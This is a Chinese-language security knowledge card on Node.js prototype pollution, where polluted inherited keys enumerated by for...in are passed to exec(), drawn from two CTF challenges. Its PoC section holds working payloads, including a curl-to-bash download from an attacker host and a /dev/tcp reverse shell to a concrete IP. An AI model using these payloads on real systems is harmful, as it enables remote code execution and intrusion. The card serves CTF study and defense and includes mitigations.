---
id: web-nodejs-prototype-pollution-forin-inherited-command-exec
title: 原型链污染继承键被 for-in 枚举并入 exec：污染命令配置对象触发 RCE（网鼎杯 2020 青龙组 notes / 0xgame dont_pollute_me）
type: scenario
domain: web
path: web/nodejs/prototype-pollution
technique: prototype-pollution-forin-inherited-command-exec
aliases:
- for in 遍历继承属性执行命令
- 原型链污染命令执行
- commands 配置污染
- undefsafe 污染 exec
- merge 污染 cmd
- 网鼎杯 2020 青龙组 notes
- 0xgame dont_pollute_me
tags:
- nodejs
- prototype-pollution
- for-in
- child-process
- exec
- ctf
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V743
  verified_at: '2026-11-14T08:15:41+08:00'
  notes: 已对照原文全文与本地61张图片(img/01-61)逐张核对，并用npm下载的undefsafe 2.0.2源码本地复现修正关键机制：edit_note传id=__proto__.aaa&author=...时，路径__proto__.aaa.author中中间键aaa不存在，undefsafe 2.0.2 break后把路径末段author写到当前父对象，即污染Object.prototype.author(及raw_note)，aaa不会被创建；/status的for...in枚举到继承键author，其值为命令字符串被exec执行——原卡写成污染aaa、执行aaa值有误，已同步修正staging与knowledge正文及PoC注释。另修正：出处ctfshow notes改为网鼎杯2020青龙组notes(原文标题)；Object.keys不枚举继承键(成立条件与审计步骤措辞)；0xgame /gotit删除逻辑实际遍历Object.keys数组下标、删不到真实键。0xgame部分(merge污染cmd+/time for-in exec、反弹shell、find / -name flag得/usr/local/share/doc/node/flag)与图58-61一致；notes反弹shell截图为外链未下载，机制已本地复现但未在真实目标复跑。
---

## 一句话结论

当 Node.js 业务用 `for...in` 遍历一个“命令配置对象”并对其值调用 `exec()` 时，原型链污染写入 `Object.prototype` 的任意键都会被 `for...in` 当作继承属性枚举出来，从而把攻击者命令插入执行列表并触发 RCE；文章中的网鼎杯 2020 青龙组 notes（undefsafe 路径赋值污染 + `/status` 执行）与 0xgame dont_pollute_me（merge 污染 `cmd` + `/time` 执行）都是同一条“污染 → 继承键被枚举 → exec”链。

## 原理

- `for...in` 遍历对象时枚举**自有和继承的可枚举属性**；`Object.prototype` 是所有普通对象的原型，向它写入键后，任何对象（包括业务里的 `commands`/`time` 配置对象）都会“多出”这个键。
- 业务代码常见的危险写法：

```js
const commands = { "script-1": "uptime", "script-2": "free -m" };
for (let index in commands) {
    exec(commands[index], {shell:'/bin/bash'}, ...);   // 继承键也被执行
}
```

  正常只有两个固定命令；污染后 `commands` 继承到攻击者键，其值被 `exec` 当命令执行。
- **网鼎杯 2020 青龙组 notes**：`Notes.edit_note` 用 `undefsafe(this.note_list, id + '.author', author)`，`id`/`author` 可控。传 `id=__proto__.aaa&author=curl IP|bash` 时（undefsafe 2.0.2），路径 `__proto__.aaa.author` 先沿 `__proto__` 走到 `Object.prototype`，因中间键 `aaa` 不存在而 break，最后把**路径末段** `author` 写到当前父对象上——即 `Object.prototype.author = 'curl IP|bash'`（第二次调用同理污染 `raw_note`），`aaa` 本身不会被创建；`/status` 里 `for (let index in commands) exec(commands[index])` 枚举到继承键 `author`，其值为命令字符串，被 `exec` 执行反弹 shell。
- **0xgame dont_pollute_me**：`/gotit` 路由尝试先删除 `Object.prototype` 上现有的污染键作为“防护”，但 `for(key in Object.keys(user.__proto__)){ delete user.__proto__[key] }` 遍历的是 `Object.keys(...)` 数组的下标（`'0','1',...`），删不到真实键名；随后 `merge(user, client)` 合并用户 JSON；`{"__proto__":{"cmd":"bash -i >& /dev/tcp/IP/4000 0>&1"}}` 重新把 `cmd` 写到原型。`/time` 路由 `for (let cmd in time) exec(time[cmd], {shell:'/bin/bash'})` 枚举到继承的 `cmd` 并执行，获得反弹 shell；`find / -name flag` 拿到 flag。
- **成立条件**：污染与命令执行发生在同一 Node 进程内（单进程 Express 常见）；命令配置对象是普通对象（原型为 `Object.prototype`）而非 `Object.create(null)`；执行点使用 `for...in` 枚举且未做 `hasOwnProperty`/自有键过滤（`Object.keys` 只返回自有键，不会命中继承的污染键）。

## 触发条件

- 应用存在原型链污染入口（merge/clone/undefsafe 等，用户可控制键名）。
- 存在“遍历对象并执行其值”的 sink：`for...in` + `exec`/`execSync`/`spawn`，或类似的配置驱动命令执行逻辑。
- 污染键与执行逻辑读取的键名一致（任意键均可，因为污染的是共享原型）。
- 攻击者能触达污染入口与执行路由，且两者在同一进程；执行命令在目标上有意义（反弹 shell 需出网）。

## 利用步骤

1. 审计源码找污染入口：用户 JSON 进入 merge/clone/undefsafe 且键名可控。
2. 找命令 sink：搜索 `for (... in ...)` 后与 `exec`/`spawn`/`execSync` 组合的代码，确认遍历对象是否为普通对象、是否过滤了继承键（`Object.keys`/`getOwnPropertyNames` 只取自有键，不构成该 sink）。
3. 构造污染载荷（`__proto__` 路径或 `constructor.prototype` 绕过过滤），把命令写到原型上的任意键。
4. 访问执行路由触发 `for...in` 枚举，继承键的值被 `exec` 执行。
5. 用反弹 shell/写文件/DNS 外带获取结果（文章用反弹 shell + `find / -name flag`）。

## PoC

网鼎杯 2020 青龙组 notes（源码见原文）：

```text
POST /edit_note
id=__proto__.aaa&author=curl http://attacker/evil.sh|bash&raw=1
```

```js
edit_note(id, author, raw) {
    undefsafe(this.note_list, id + '.author', author);   // 中间键 aaa 不存在 → 路径末段 author 直接写到 Object.prototype
    undefsafe(this.note_list, id + '.raw_note', raw);    // 同理污染 Object.prototype.raw_note
}
// /status
for (let index in commands) {
    exec(commands[index], {shell:'/bin/bash'}, ...);      // 执行继承键 author 的值（命令字符串）
}
```

0xgame dont_pollute_me：

```json
{"__proto__":{"cmd":"bash -i >& /dev/tcp/1.13.251.106/4000 0>&1"}}
```

```js
// /gotit：删除逻辑遍历的是 Object.keys 数组下标，删不到污染键；merge 重新污染
for (key in Object.keys(user.__proto__)) { delete user.__proto__[key]; }
merge(user, client);
// /time：for...in 遍历命令配置
for (let cmd in time) { exec(time[cmd], {shell:'/bin/bash'}, ...); }
```

文章实测反弹 shell 成功并执行 `find / -name flag` 找到 `/usr/local/share/doc/node/flag`。

## 变体与关联

- 污染入口替换：merge/JSON.parse（`web-nodejs-prototype-pollution-merge-json-parse`）、undefsafe、`constructor.prototype` 过滤绕过（`web-nodejs-prototype-pollution-filter-bypass`）、各 npm 库 sink（`web-nodejs-prototype-pollution-library-sinks`）。
- 同属“污染被业务读取”的其它 gadget：未声明标识符 + `Function(query)(query)`（`web-nodejs-prototype-pollution-undeclared-identifier-function-rce`）、模板引擎 AST 注入（ejs/jade/pug 卡）、`NODE_OPTIONS` 预加载（`web-nodejs-prototype-pollution-node-options-preload-rce`）。
- 防御绕过变体：先删原型自有键的“防护”本身实现有误（遍历下标删不到真实键），且无法阻止后续 merge 重新写入；只过滤 `__proto__` 字面量可用 `constructor.prototype` 绕过。

## 检测与防御

- 不要用 `for...in` 遍历配置对象后执行其值；改用 `Object.keys`/`Object.getOwnPropertyNames` 并只处理白名单键，或使用固定映射而非对象遍历。
- 配置容器使用 `Object.create(null)`，避免继承 `Object.prototype`；对用户输入 merge 前过滤 `__proto__`/`constructor`/`prototype`。
- 运行时 `Object.freeze(Object.prototype)`；监控原型异常键与 `for...in` 执行链上的未知命令。
- 禁止把用户可控值直接作为 `exec` 参数；命令白名单/参数化调用（`execFile` + 固定参数数组）。
- CTF/审计视角：看到 `for (... in obj) exec(obj[key])` 就应检查同进程是否存在原型污染入口。
